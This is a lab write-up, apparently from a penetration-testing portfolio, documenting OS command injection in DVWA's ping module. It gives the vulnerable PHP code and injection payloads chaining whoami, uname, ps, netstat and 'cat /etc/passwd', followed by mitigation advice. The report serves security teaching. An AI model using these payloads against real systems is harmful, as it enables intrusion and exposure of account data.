# Finding 03 — Command Injection

<div align="center">

![Severity](https://img.shields.io/badge/Severity-Critical-critical?style=for-the-badge)
![OWASP](https://img.shields.io/badge/OWASP-A03%3A%20Injection-red?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Exploited-darkred?style=for-the-badge)
![Tool](https://img.shields.io/badge/Tool-DVWA%20UI%20%2B%20Burp-FF6633?style=for-the-badge)

</div>

---

## 📋 Vulnerability Summary

| Field              | Details                                                       |
| ------------------ | ------------------------------------------------------------- |
| **Vulnerability**  | OS Command Injection                                          |
| **Location**       | `http://localhost:8080/dvwa/vulnerabilities/exec/`            |
| **Parameter**      | `ip` (POST parameter)                                         |
| **Severity**       | 🔴 Critical                                                   |
| **OWASP Category** | A03:2021 — Injection                                          |
| **CVSS Score**     | 9.8 (Critical)                                                |
| **Impact**         | Full server OS access, file system exposure, lateral movement |

---

## Description

Command Injection is one of the most severe vulnerabilities a web application can have. It occurs when an application takes user-supplied input and passes it **directly to an operating system shell function** — such as PHP's `exec()`, `system()`, or `shell_exec()` — without sanitizing it first.

The classic scenario is a utility feature that performs a network operation, such as a ping tool. The application takes an IP address from the user and constructs a shell command like this:

```php
// The application builds this shell command using your input
$command = "ping -c 4 " . $_POST['ip'];
system($command);
```

This is a perfectly reasonable piece of functionality — but the lack of input validation means an attacker can use **shell metacharacters** to break out of the intended command and append arbitrary OS commands of their own. The web server has no idea the input was tampered with; it simply executes whatever string lands in the `system()` call.

The reason this is rated Critical — rather than just High — is that it bypasses the application layer entirely. SQL Injection gives you access to the database. XSS lets you attack other users. Command Injection gives you a direct foothold on the **underlying operating system**, which is the most powerful position an attacker can achieve short of physical access to the server.

---

## Exploitation

### Step 1 — Understand the Target Function

The DVWA ping module accepts an IP address and runs it through the system's ping utility. The application's back-end code is effectively constructing:

```bash
ping -c 4 [USER_INPUT]
```

The vulnerability is that `[USER_INPUT]` is placed directly into this command without any validation.

### Step 2 — Chain Commands Using Shell Metacharacters

Shell metacharacters are special characters that the operating system's command interpreter recognizes as control signals. By injecting these characters alongside a legitimate IP address, an attacker can append additional commands:

```bash
# Semicolon — runs both commands regardless of success/failure
127.0.0.1; whoami

# Double ampersand — runs the second command only if the first succeeds
127.0.0.1 && id

# Pipe — passes output of first command as input to second
127.0.0.1 | pwd
```

All three payloads above were tested. All three executed successfully, confirming that none of these characters are being filtered.

### Step 3 — Escalate to Reconnaissance

With command execution confirmed, the next step is reconnaissance — understanding the environment before attempting deeper exploitation:

```bash
# Reveal OS version and kernel — useful for identifying privilege escalation exploits
127.0.0.1; uname -a

# List all running processes — reveals what services are active on the server
127.0.0.1; ps

# Display all open network connections and listening ports
127.0.0.1; netstat -an
```

### Step 4 — Read Sensitive System Files

```bash
127.0.0.1; cat /etc/passwd
```

This reads the system's user account file and prints every account on the server — including usernames, home directories, and default shells. While `/etc/passwd` doesn't contain password hashes (those are in `/etc/shadow`), it reveals valid usernames that can be used for further attacks. The `root` and `www-data` entries are particularly valuable for an attacker planning privilege escalation.

---

## 📸 Proof of Exploitation

![Command Injection Result](command_injection1.jpeg)
![Command Injection Result](command_injection2.jpeg)

_The injected payload `127.0.0.1; cat /etc/passwd` — the server first executes the legitimate ping, then executes the chained OS command, returning the full contents of `/etc/passwd` directly in the browser response._

---

## Mitigation

**Primary Fix — Avoid Shell Functions Entirely**

The most effective mitigation is to never use functions that invoke a system shell with user-supplied data. Most languages provide library-level alternatives that do not invoke a shell at all — they execute the target program directly, meaning shell metacharacters are treated as literal characters and have no special meaning:

**Additional Hardening Measures**

Running the web server process as a **low-privilege user** (`www-data`) with minimal filesystem permissions significantly limits the damage an attacker can do even if command injection is achieved — they will find themselves constrained to only the directories the web server needs to read. Implement network-level controls so that the web server process cannot make **outbound connections** to arbitrary hosts — this prevents an attacker from downloading additional tools or establishing a reverse shell. Regular security code reviews that specifically look for uses of `system()`, `exec()`, `shell_exec()`, `popen()`, and `passthru()` can catch these vulnerabilities before deployment.

---

<div align="center">

_← [Previous: 02 — XSS](../02-xss/finding.md) &nbsp;|&nbsp; [Back to Index](../README.md) &nbsp;|&nbsp; [Next: 04 — File Upload →](../04-file-upload/finding.md)_

</div>
